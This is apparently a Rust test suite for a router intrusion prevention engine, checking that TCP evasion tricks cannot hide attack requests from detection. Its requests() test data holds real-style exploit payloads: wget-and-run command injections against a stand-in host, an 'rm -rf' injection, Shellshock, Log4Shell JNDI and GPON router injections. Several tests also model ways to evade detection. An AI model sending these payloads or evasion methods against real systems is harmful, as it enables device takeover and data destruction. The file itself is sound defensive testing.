//! The same requests, delivered in many ways that TCP and small web servers allow. All data is generated and harmless.
//!
//! What a server reads must have been read here too, and an ordinary upload must arrive over a bad line. More cases:
//! CASES=1000000 SEED=7 cargo test --release --test delivery
use karamazov_ips::engine::{Engine, Settings, Verdict};
use karamazov_ips::packet::{ACK, FIN, SYN, URG};
use karamazov_ips::rules::{Loaded, Net};

const RULES: &str = include_str!("../../../../openwrt/karamazov-ips/files/ips.rules");
const OUTSIDE: [u8; 4] = [203, 0, 113, 5];
const INSIDE: [u8; 4] = [192, 168, 1, 10];
/// The sequence number of the first byte of the request.
const FIRST: u32 = u32::MAX - 700;

fn setting(name: &str, other: u64) -> u64 {
    std::env::var(name)
        .ok()
        .and_then(|s| s.parse().ok())
        .unwrap_or(other)
}

struct Dice(u64);

impl Dice {
    fn next(&mut self) -> u64 {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }
    fn roll(&mut self, n: usize) -> usize {
        (self.next() % n.max(1) as u64) as usize
    }
    fn chance(&mut self, percent: usize) -> bool {
        self.roll(100) < percent
    }
}

#[derive(Clone, Copy, Default, PartialEq, Eq)]
enum Kind {
    #[default]
    Good,
    /// With an old clock value: the receiver throws it away.
    Old,
    /// With a signature that the receiver has no key for: it throws it away.
    Signed,
    /// The first packet of all, with data.
    First,
}

#[derive(Clone, Default)]
struct Part {
    at: usize,
    data: Vec<u8>,
    /// Milliseconds before it is sent.
    wait: u64,
    kind: Kind,
    /// The place after a byte marked as urgent.
    urgent: usize,
    last: bool,
}

/// A server that keeps the first version of each byte and leaves urgent bytes out.
#[derive(Default)]
struct Server {
    got: Vec<Option<u8>>,
    urgent: Vec<usize>,
    reset: bool,
}

impl Server {
    fn take(&mut self, p: &Part) {
        if self.reset || matches!(p.kind, Kind::Old | Kind::Signed) {
            return;
        }
        let end = p.at + p.data.len();
        if self.got.len() < end {
            self.got.resize(end, None);
        }
        for (i, b) in p.data.iter().enumerate() {
            self.got[p.at + i].get_or_insert(*b);
        }
        if p.urgent > 0 {
            self.urgent.push(p.at + p.urgent - 1);
        }
    }

    fn read(&self) -> Vec<u8> {
        self.got
            .iter()
            .enumerate()
            .map_while(|(i, b)| b.map(|b| (i, b)))
            .filter(|(i, _)| !self.urgent.contains(i))
            .map(|(_, b)| b)
            .collect()
    }
}

struct Lab {
    engine: Engine,
    prevent: bool,
    port: u16,
    now: u64,
    /// Whether the last packet of the handshake comes before the data.
    greets: bool,
    alerts: usize,
}

impl Lab {
    fn new(prevent: bool) -> Lab {
        let mut loaded = Loaded::default();
        loaded.add(RULES, 1000);
        let settings = Settings {
            prevent,
            home: vec![Net::parse("192.168.0.0/16").unwrap()],
            max_flows: 4096,
            max_held: 4 << 20,
            spared: Vec::new(),
        };
        Lab {
            engine: Engine::new(loaded.rules, settings),
            prevent,
            port: 2000,
            now: 1,
            greets: true,
            alerts: 0,
        }
    }

    fn packet(&mut self, reply: bool, seq: u32, ack: u32, flags: u8, part: &Part) -> Verdict {
        let client = (OUTSIDE, self.port);
        let server = (INSIDE, 80);
        let (from, to) = if reply { (server, client) } else { (client, server) };
        let mut options = vec![1, 1, 8, 10];
        let clock = 1_000_000 + self.now as u32 - if part.kind == Kind::Old { 50_000 } else { 0 };
        options.extend(clock.to_be_bytes());
        // The server repeats the client's clock.
        options.extend(clock.to_be_bytes());
        if part.kind == Kind::Signed {
            options.extend([1, 1, 19, 18]);
            options.extend([7; 16]);
        }
        let mut p = vec![0x45, 0];
        p.extend(((40 + options.len() + part.data.len()) as u16).to_be_bytes());
        p.extend([0, 0, 0, 0, 64, 6, 0, 0]);
        p.extend(from.0);
        p.extend(to.0);
        p.extend(from.1.to_be_bytes());
        p.extend(to.1.to_be_bytes());
        p.extend(seq.to_be_bytes());
        p.extend(ack.to_be_bytes());
        // In prevent, the firewall clears the urgent mark before the packet is read.
        let urgent = part.urgent > 0 && !self.prevent;
        let flags = flags | if urgent { URG } else { 0 };
        p.extend([(5 + options.len() as u8 / 4) << 4, flags, 4, 0, 0, 0]);
        p.extend((part.urgent as u16).to_be_bytes());
        p.extend(options);
        p.extend(&part.data);
        let mut alerts = Vec::new();
        let verdict = self.engine.packet(&p, reply, self.now, &mut alerts);
        self.alerts += alerts.len();
        verdict
    }

    fn open(&mut self, with: Option<&Part>) -> Option<Verdict> {
        self.port = if self.port > 60_000 { 1024 } else { self.port + 1 };
        self.now += 130_000;
        self.engine.tidy(self.now);
        let none = Part::default();
        let first = with.map(|p| self.packet(false, FIRST.wrapping_sub(1), 0, SYN, p));
        let size = with.map_or(0, |p| p.data.len());
        self.packet(true, 4999, FIRST.wrapping_add(size as u32), SYN | ACK, &none);
        if self.greets {
            self.packet(false, FIRST.wrapping_add(size as u32), 5000, ACK, &none);
        }
        first
    }

    fn send(&mut self, part: &Part, server: &mut Server) -> bool {
        self.now += part.wait;
        let flags = ACK | if part.last { FIN } else { 0 };
        let mut part = part.clone();
        if self.prevent {
            part.urgent = 0;
        }
        let verdict = self.packet(false, FIRST.wrapping_add(part.at as u32), 5000, flags, &part);
        match verdict {
            Verdict::Pass => server.take(&part),
            Verdict::Drop => return false,
            Verdict::Reset(_) => server.reset = true,
        }
        verdict == Verdict::Pass
    }

    /// Whether the server read `want` to its end without an alert.
    fn hidden(&mut self, parts: &[Part], want: &[u8]) -> bool {
        self.alerts = 0;
        let mut server = Server::default();
        let mut parts = parts;
        if let Some((first, rest)) = parts.split_first().filter(|(p, _)| p.kind == Kind::First) {
            match self.open(Some(first)) {
                Some(Verdict::Pass) => server.take(first),
                _ => return false,
            }
            parts = rest;
        } else {
            self.open(None);
        }
        for part in parts {
            self.send(part, &mut server);
        }
        self.alerts == 0 && !server.reset && server.read().ends_with(want)
    }
}

fn pieces(data: &[u8], size: usize) -> Vec<Part> {
    let part = |(i, d): (usize, &[u8])| Part {
        at: i * size,
        data: d.to_vec(),
        wait: 1,
        ..Part::default()
    };
    data.chunks(size).enumerate().map(part).collect()
}

fn requests() -> Vec<String> {
    let post = |page: &str, body: &str| {
        let size = body.len();
        format!("POST {page} HTTP/1.1\r\nHost: d.example\r\nContent-Length: {size}\r\n\r\n{body}")
    };
    let get = |page: &str, header: &str| format!("GET {page} HTTP/1.1\r\nHost: d.example\r\n{header}\r\n");
    vec![
        get("/cgi-bin/;cd+/tmp;wget+http://198.51.100.9/a.sh;sh+a.sh", ""),
        get(
            "/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.9/jaws;sh+/tmp/jaws",
            "",
        ),
        get("/", "User-Agent: () { :; }; /bin/bash -c 'id'\r\n"),
        get("/", "User-Agent: ${jndi:ldap://198.51.100.9/a}\r\n"),
        post(
            "/GponForm/diag_Form?images/",
            "XWebPageName=diag&dest_host=`busybox+wget+http://198.51.100.9/g`&ipv=0",
        ),
        post(
            "/set.cgi",
            r#"{"ntp":"a;wget http://198.51.100.9/x -O /tmp/x;sh /tmp/x"}"#,
        ),
    ]
}

/// With one urgent byte in each piece.
fn with_urgent_bytes(data: &[u8], size: usize) -> Vec<Part> {
    let (mut parts, mut at) = (Vec::new(), 0);
    for piece in data.chunks(size) {
        let mut data = piece.to_vec();
        let place = piece.len() / 2;
        data.insert(place, b'~');
        parts.push(Part {
            at,
            urgent: place + 1,
            wait: 1,
            data,
            ..Part::default()
        });
        at += piece.len() + 1;
    }
    parts
}

#[test]
fn no_delivery_hides_a_request() {
    type Way = (&'static str, fn(&[u8]) -> Vec<Part>);
    let ways: [Way; 7] = [
        ("small pieces", |q| pieces(q, 7)),
        ("backwards", |q| pieces(q, 24).into_iter().rev().collect()),
        ("the first piece more than a second late", |q| {
            let mut parts = pieces(q, 24);
            parts[1..].rotate_left(1);
            parts.rotate_left(1);
            let n = parts.len();
            parts[n - 2].wait = 1100;
            parts
        }),
        ("5 KB with an old clock first", |q| {
            let mut parts = pieces(&[b'a'; 5600], 1400);
            parts.iter_mut().for_each(|p| p.kind = Kind::Old);
            parts.insert(
                0,
                Part {
                    data: q[..1].to_vec(),
                    ..Part::default()
                },
            );
            parts.extend(pieces(q, 7));
            parts
        }),
        ("5 KB with a signature first", |q| {
            let mut parts = pieces(&[b'a'; 5600], 1400);
            parts.iter_mut().for_each(|p| p.kind = Kind::Signed);
            parts.extend(pieces(q, 7));
            parts
        }),
        ("in the first packet of all", |q| {
            let mut parts = pieces(q, 40);
            parts[0].kind = Kind::First;
            parts
        }),
        ("whole in the first packet of all", |q| {
            let mut parts = pieces(q, 1400);
            parts[0].kind = Kind::First;
            parts
        }),
    ];
    for prevent in [true, false] {
        let mut lab = Lab::new(prevent);
        for greets in [true, false] {
            lab.greets = greets;
            for (name, way) in &ways {
                for q in requests() {
                    assert!(
                        !lab.hidden(&way(q.as_bytes()), q.as_bytes()),
                        "{name}, prevent {prevent}, greets {greets}: {q}"
                    );
                }
            }
        }
    }
    let mut lab = Lab::new(false);
    for q in requests() {
        assert!(
            !lab.hidden(&with_urgent_bytes(q.as_bytes(), 9), q.as_bytes()),
            "{q}"
        );
    }
}

/// Seen with nginx 1.24 and BusyBox httpd 1.36: they answer these.
#[test]
fn no_form_of_a_request_hides_it() {
    let mut lab = Lab::new(true);
    let mut check = |name: &str, q: &str, last: bool| {
        for size in [1400, 50] {
            let mut parts = pieces(q.as_bytes(), size);
            parts.last_mut().unwrap().last = last;
            assert!(!lab.hidden(&parts, q.as_bytes()), "{name}: {q}");
            // The end in a packet of its own.
            if last {
                parts.last_mut().unwrap().last = false;
                parts.push(Part {
                    at: q.len(),
                    last: true,
                    ..Part::default()
                });
                assert!(!lab.hidden(&parts, q.as_bytes()), "{name}, end alone: {q}");
            }
        }
    };
    for q in requests() {
        check("two spaces", &q.replacen(' ', "  ", 1), false);
        check("a tab", &q.replacen(' ', "\t", 1), false);
        let padding = format!("\r\n{}", format!("X-A: {}\r\n", "a".repeat(59)).repeat(140));
        check("9 KB of other headers", &q.replacen("\r\n", &padding, 1), false);
        let twice = format!("\r\n{}", format!("X-A: {}\r\n", "a".repeat(59)).repeat(400));
        check("26 KB of other headers", &q.replacen("\r\n", &twice, 1), false);
        if q.starts_with("GET") {
            check("no empty line, then the end", &q[..q.len() - 2], true);
        }
        if q.contains("wget") && q.starts_with("GET") {
            let line = q.split(" HTTP").next().unwrap();
            check("no version", &format!("{line}\r\n"), false);
        }
    }
    let json = &requests()[5];
    check(
        "characters by number",
        &json
            .replacen("wget", "\\u0077g\\u0065t", 1)
            .replacen("http://", "http:\\/\\/", 1),
        false,
    );
}

/// Random mixtures of the above.
#[test]
fn random_deliveries() {
    let cases = setting("CASES", 3000);
    let seed = setting("SEED", 1);
    let requests = requests();
    let mut stopped = [0u64; 2];
    for prevent in [true, false] {
        let mut lab = Lab::new(prevent);
        for case in 0..cases {
            let mut dice = Dice(seed << 40 | case);
            let mut all = Vec::new();
            for _ in 0..dice.roll(3) {
                let size = dice.roll(3000);
                all.extend(format!("POST /a HTTP/1.1\r\nHost: d\r\nContent-Length: {size}\r\n\r\n").bytes());
                all.extend((0..size).map(|_| b'a' + dice.roll(26) as u8));
            }
            let request = &requests[dice.roll(requests.len())];
            all.extend(request.bytes());
            // At most as many parts as can wait for a missing one.
            let size = 1 + all.len() / 20 + dice.roll(1300);
            let mut parts = pieces(&all, size);
            for part in &mut parts {
                part.wait = [1, 1, 20, 1100][dice.roll(4)];
            }
            match dice.roll(4) {
                0 => {}
                1 => {
                    let (a, b) = (dice.roll(parts.len()), dice.roll(parts.len()));
                    parts.swap(a, b);
                }
                2 => {
                    let part = parts.remove(dice.roll(parts.len()));
                    parts.push(part);
                }
                _ => {
                    for i in (1..parts.len()).rev() {
                        let j = dice.roll(i + 1);
                        parts.swap(i, j);
                    }
                }
            }
            // Parts for nobody, and honest repeats.
            for _ in 0..dice.roll(4) {
                let mut part = parts[dice.roll(parts.len())].clone();
                if dice.chance(70) {
                    part.data.iter_mut().for_each(|b| *b = b'a' + (*b % 26));
                    part.kind = if dice.chance(50) { Kind::Old } else { Kind::Signed };
                }
                let place = dice.roll(parts.len() + 1);
                parts.insert(place, part);
            }
            lab.greets = dice.chance(70);
            let hidden = lab.hidden(&parts, request.as_bytes());
            assert!(
                !hidden,
                "case {case} of seed {seed}, prevent {prevent}: {request}"
            );
            stopped[usize::from(prevent)] += u64::from(lab.alerts > 0);
        }
    }
    println!(
        "{cases} cases each: reported {} in detect, {} in prevent",
        stopped[0], stopped[1]
    );
}

/// Ordinary uploads, over a line that loses packets on both sides of the router. Some pass the program unread, as when
/// it cannot keep up. Every upload must arrive, without an alert.
#[test]
fn uploads_arrive_over_bad_lines() {
    const SIZE: usize = 1400;
    let cases = setting("CASES", 3000) / 10;
    let seed = setting("SEED", 1);
    for (loss, unread, slow) in [(1, 0, 300), (5, 2, 300), (5, 2, 1100), (20, 5, 1100)] {
        let mut lab = Lab::new(true);
        let mut stuck = 0;
        for case in 0..cases {
            let mut dice = Dice(seed << 40 | 1 << 39 | case);
            let size = 200 + dice.roll(60_000);
            let mut body =
                format!("POST /up HTTP/1.1\r\nHost: d\r\nContent-Length: {size}\r\n\r\n").into_bytes();
            body.extend((0..size).map(|_| b'a' + dice.roll(26) as u8));
            lab.open(None);
            let mut server = Server::default();
            let count = (body.len() + SIZE - 1) / SIZE;
            let mut there = vec![false; count];
            // What is lost comes again after a while, later each time, and new data goes on meanwhile.
            let mut again: Vec<(u64, usize, u32)> = Vec::new();
            let (mut next, mut time, mut tries) = (0, 0u64, 0);
            while let Some(base) = there.iter().position(|t| !t) {
                again.sort_unstable();
                let (i, times) = match again.first() {
                    Some(&(at, i, times)) if at <= time || next == count || next >= base + 20 => {
                        time = time.max(at);
                        again.remove(0);
                        (i, times)
                    }
                    _ => {
                        next += 1;
                        (next - 1, 0)
                    }
                };
                tries += 1;
                if times > 25 || tries > 20_000 {
                    stuck += 1;
                    break;
                }
                time += dice.roll(30) as u64;
                lab.now = lab.now.max(1) + 1;
                let start = i * SIZE;
                let part = Part {
                    at: start,
                    data: body[start..body.len().min(start + SIZE)].to_vec(),
                    ..Part::default()
                };
                let now = lab.now;
                lab.now = now + time;
                let on_the_way = !dice.chance(loss);
                let passed = on_the_way && (dice.chance(unread) || lab.send(&part, &mut Server::default()));
                lab.now = now;
                if passed && !dice.chance(loss) {
                    server.take(&part);
                    there[i] = true;
                } else {
                    again.push((time + slow * (1 << times.min(4)), i, times + 1));
                }
            }
            lab.now += time;
            assert!(server.read() == body || stuck > 0);
        }
        let c = lab.engine.counters;
        println!("loss {loss} %, unread {unread} %, again after {slow} ms: {cases} uploads, {stuck} stuck, {} alerts, {} conflicts, {} gaps", lab.alerts, c.conflicts, c.gaps);
        assert_eq!((stuck, lab.alerts), (0, 0));
    }
}
